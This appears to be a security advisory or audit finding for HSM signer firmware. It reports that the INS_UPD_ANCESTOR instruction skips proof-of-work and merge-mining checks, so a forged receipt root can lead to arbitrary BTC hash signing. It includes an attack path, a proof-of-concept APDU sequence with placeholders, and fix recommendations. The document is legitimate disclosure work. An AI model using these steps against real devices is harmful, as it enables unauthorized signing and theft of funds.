# Missing Validation in INS_UPD_ANCESTOR Enables Arbitrary BTC Hash Signing

## Overview
The signer accepts attacker-supplied ancestor updates without verifying proof-of-work or merge-mining data for appended blocks. The last supplied block’s `receipt_root` is blindly committed to persistent state, and subsequent signing flows trust this root when validating receipts. An attacker can therefore forge a receipt root and present a matching fabricated receipt/Merkle proof to reach `STATE_AUTH_SIGN`, obtaining signatures with the BTC key for arbitrary hashes/pegouts.

## Impact
- Integrity: High — attacker can make the device sign arbitrary BTC transaction hashes under the BTC key ID, bypassing on-chain authorization.
- Confidentiality/Availability: None directly.
- Scope: Same device context.

## Evidence (default firmware signer)
- No validation of appended blocks beyond parent chaining: [firmware/src/powhsm/src/bc_ancestor.c](firmware/src/powhsm/src/bc_ancestor.c#L320-L399)
- Forged `receipt_root` persisted as trusted state: [firmware/src/powhsm/src/bc_ancestor.c](firmware/src/powhsm/src/bc_ancestor.c#L73-L76)
- Signing trusts persisted root and transitions to signing state on match: [firmware/src/powhsm/src/auth_trie.c](firmware/src/powhsm/src/auth_trie.c#L235-L242)
- Final dangerous sink: BTC hash signed once `STATE_AUTH_SIGN` is reached: [firmware/src/powhsm/src/auth.c](firmware/src/powhsm/src/auth.c#L98-L107)

Key snippet (no validation comment):
```
// We have received the whole BTC merge mining header.
// Since we aren't validating blocks here, after validating parent chaining we can ask for next block or leave.
if (HAS_FLAG(block.flags, MM_HEADER_RECV)) {
    if (curr_block == 0) {
        bc_upd_ancestor_prologue();
    } else if (HNEQ(aux_bc_st.prev_parent_hash, block.block_hash)) {
        FAIL(CHAIN_MISMATCH);
    }
    // ... success writes block.receipt_root to state
}
```

## Comparative Analysis (`INS_ADVANCE` vs `INS_UPD_ANCESTOR`)

The `INS_ADVANCE` instruction correctly implements block validation, whereas `INS_UPD_ANCESTOR` does not. The following table highlights the critical missing controls:

- **PoW Validation**: `INS_ADVANCE` calls `check_difficulty` (bc_advance.c), whereas `INS_UPD_ANCESTOR` **MISSING** (Bypassed explicitly).
- **Merge Mining Proof**: `INS_ADVANCE` validates Coinbase Txn & Merkle Proof, whereas `INS_UPD_ANCESTOR` **MISSING** (Stops at MM Header).
- **MM Hash Validation**: `INS_ADVANCE` calls `validate_mm_hash`, whereas `INS_UPD_ANCESTOR` **MISSING**.
- **Tip Consistency**: `INS_ADVANCE` enforces chain continuity, whereas `INS_UPD_ANCESTOR` checks parent hash only.
- **Chain Verification**: `INS_ADVANCE` validates headers + PoW + MM, whereas `INS_UPD_ANCESTOR` validates parent hash only.

## Root Cause
`INS_UPD_ANCESTOR` allows the host to dictate the "truth" of the blockchain state by appending blocks without full PoW or Merge Mining validation.
Specifically:
1. It does not invoke `check_difficulty`, allowing any difficulty/PoW to be accepted.
2. It does not require the Coinbase Transaction, bypassing the check that proves the block was actually merged-mined with Bitcoin (`validate_cb_txn_hash`, `validate_mm_hash`).
3. It blindly trusts the `receipt_root` provided in the header.

## Attack Path
1) Call `INS_UPD_ANCESTOR` with `expected_blocks = 2`.
   - Block 0: real current ancestor/best block header (to satisfy chaining tip check).
   - Block 1: synthetic child header with `parent_hash = block0_hash` and attacker-chosen `receipt_root`.
   - No PoW or difficulty verification is performed for block 1.
2) The device stores `block.receipt_root` from block 1 into `N_bc_state.ancestor_receipt_root`.
3) Run `INS_SIGN` (BTC path). Supply:
   - A fabricated RSK receipt whose log topics and tx-hash field match your forged BTC tx hash.
   - A fabricated Merkle proof that hashes to the forged `receipt_root`.
4) `auth_trie` accepts the proof because it matches the forged root, transitions to `STATE_AUTH_SIGN`, and `seed_sign` signs the attacker’s BTC hash.

## Proof of Concept (not executed; deterministic steps)
**Prereqs:** device unlocked/onboarded; network access to signer interface.

1. Update ancestor with forged root
```
# APDU sequence (hex, high-level)
# a) OP_UPD_ANCESTOR_INIT with expected_blocks=02
80 30 00 00 04 00 00 00 02
# b) OP_UPD_ANCESTOR_HEADER_META for block0 (real header RLP len)
80 30 10 00 <len0_bytes>
# c) OP_UPD_ANCESTOR_HEADER_CHUNK feed full block0 header (real)
80 30 20 00 <chunked real header RLP>
# d) OP_UPD_ANCESTOR_HEADER_META for block1 (fake header len)
80 30 10 00 <len1_bytes>
# e) OP_UPD_ANCESTOR_HEADER_CHUNK feed fake header where:
#    parent = block0 hash, receipt_root = FORGED_ROOT, merkle root/difficulty arbitrary
80 30 20 00 <chunked fake header RLP>
```
**Expected result:** device replies `OP_UPD_ANCESTOR_SUCCESS` and persists `ancestor_receipt_root = FORGED_ROOT`.

2. Trigger unauthorized BTC signing
```
# INS_SIGN flow (simplified P1 sequence)
# P1_PATH: send BTC path + forged sig hash placeholder
80 02 01 00 29 <m/44'/0'/0'/0/0 path bytes> <tx_hash_placeholder>
# P1_BTC: send BTC tx to derive tx_hash matching forged receipt topic
80 02 02 00 <btc_tx_chunks>
# P1_RECEIPT: send fabricated RSK receipt embedding the forged tx hash in topic_2
80 02 04 00 <forged_receipt_chunks>
# P1_MERKLEPROOF: send fabricated Merkle proof hashing to FORGED_ROOT
80 02 08 00 <forged_merkle_nodes>
```
**Expected result:** device responds with BTC signature over attacker-chosen hash (`sig_size` bytes in final response).

## Recommendations
1.  **Parity with `INS_ADVANCE`**: Port the validation logic from `bc_advance.c` to `bc_ancestor.c`.
    - Ensure `bc_mm_header_received` logic is invoked (or replicated) to enforce `check_difficulty` and `validate_mm_hash`.
2.  **Verify Merge Mining**: Update `INS_UPD_ANCESTOR` protocol to require the Coinbase Transaction and Merkle Proof.
    - Validate them using `validate_cb_txn_hash` and `validate_merkle_proof`, mirroring the strict checks in `bc_advance.c`.
3.  **Restrict Access**: If memory or performance constraints prevent full validation, `INS_UPD_ANCESTOR` must be removed from production firmware or gated behind a manufacturer signature/attestation to prevents unauthorized state manipulation.

## Exploitability
- ExploitabilityScore = 3.6 (Network 1.0 + None 1.0 + Medium 0.6 + None 1.0).
- Confidence: High (complete trace with code evidence and deterministic attack steps).
- **Severity**: CRITICAL. This bypasses the primary security mandate of the HSM.
